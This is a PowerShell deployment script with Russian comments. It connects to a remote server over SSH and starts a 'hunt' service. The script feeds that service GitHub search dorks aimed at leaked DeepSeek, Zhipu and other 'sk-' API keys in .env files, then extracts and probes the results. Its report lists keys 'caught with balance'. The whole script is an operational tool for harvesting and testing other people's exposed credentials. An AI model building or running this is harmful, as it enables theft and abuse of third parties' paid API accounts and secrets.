# Включение охоты на VDS: токены источников, рестарт, проверка, прогоны, пробы.
# Запуск: powershell -ExecutionPolicy Bypass -File deploy\hunt.ps1
$ErrorActionPreference = "Stop"
Import-Module Posh-SSH

. (Join-Path $PSScriptRoot "_env.ps1")
$Ip    = $env:FW_HOST
$User  = $env:FW_USER
$Plain = $env:FW_PASS

$GhToken = $env:GITHUB_TOKEN
$GeToken = $env:GITEE_TOKEN

$pw   = ConvertTo-SecureString $Plain -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential($User, $pw)
$s    = New-SSHSession -ComputerName $Ip -Credential $cred -AcceptKey -ConnectionTimeout 30
function Remote($cmd, $timeout = 300) {
    (Invoke-SSHCommand -SessionId $s.SessionId -Command $cmd -TimeOut $timeout).Output
}

Write-Host "== вписываем токены источников и включаем AUTO_START:"
Remote @"
sed -i 's|^GITHUB_TOKEN=.*|GITHUB_TOKEN=$GhToken|' /etc/fw/fw.env
sed -i 's|^GITEE_TOKEN=.*|GITEE_TOKEN=$GeToken|' /etc/fw/fw.env
sed -i 's|^AUTO_START=.*|AUTO_START=1|' /etc/fw/fw.env
grep -E '^(ROLE|GATEWAY_PORT|AUTO_START|BROWSER|GITHUB_TOKEN=.{8})' /etc/fw/fw.env | sed 's/\(GITHUB_TOKEN=........\).*/\1.../'
"@

Write-Host "== рестарт и состояние:"
Remote "systemctl restart fw-all; sleep 2; systemctl is-active fw-all"
Remote "curl -s -m 5 http://127.0.0.1:8080/health"
$admin = Remote "sed -n 's/^ADMIN_TOKEN=//p' /etc/fw/fw.env"
$admin = $admin.Trim()
Remote "sleep 1; curl -s -m 5 'http://127.0.0.1:8080/admin/status?token=$admin'"

Write-Host "== внешний доступ к шлюзу:"
$gw = Remote "sed -n 's/^GATEWAY_TOKEN=//p' /etc/fw/fw.env"
$gw = $gw.Trim()
Remote "curl -s -m 5 -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8790/health"

Write-Host "== прогоны github по доркам (лимит 10/мин):"
$dorks = @(
    'DEEPSEEK_API_KEY filename:.env',
    'ZHIPU_API_KEY filename:.env',
    '"DEEPSEEK_API_KEY=sk-"',
    '"ZHIPU_API_KEY=" filename:.env',
    '"api.z.ai" filename:.env',
    'sk- filename:.env -filename:.env.example'
)
foreach ($d in $dorks) {
    $body = '{"dork":"' + $d + '"}'
    $out = Remote ("curl -s -m 480 -X POST -H 'Content-Type: application/json' -d '" + $body + "' 'http://127.0.0.1:8080/admin/run/github?token=$admin'") 600
    Write-Host ("  {0} -> {1}" -f $d, ($out -join ' '))
    Start-Sleep -Seconds 7
}

Write-Host "== extract и пробы:"
Remote "curl -s -m 240 -X POST 'http://127.0.0.1:8080/admin/extract?token=$admin'"
Remote "curl -s -m 240 -X POST -H 'Content-Type: application/json' -d '{\"all_pending\":true}' 'http://127.0.0.1:8080/admin/probe?token=$admin'"

Write-Host "== отчёт:"
Remote "curl -s -m 60 -X POST 'http://127.0.0.1:8080/admin/report?token=$admin'"
Remote "curl -s -m 10 'http://127.0.0.1:8080/admin/report/latest?token=$admin' | grep -A6 'ПОЙМАННЫЕ\|поймано с балансом'"

Write-Host "== журнал, последние 15 строк:"
Remote "tail -15 /var/lib/fw/data/journal/*.log | tail -15"

Remove-SSHSession -SessionId $s.SessionId | Out-Null
Write-Host "готово"
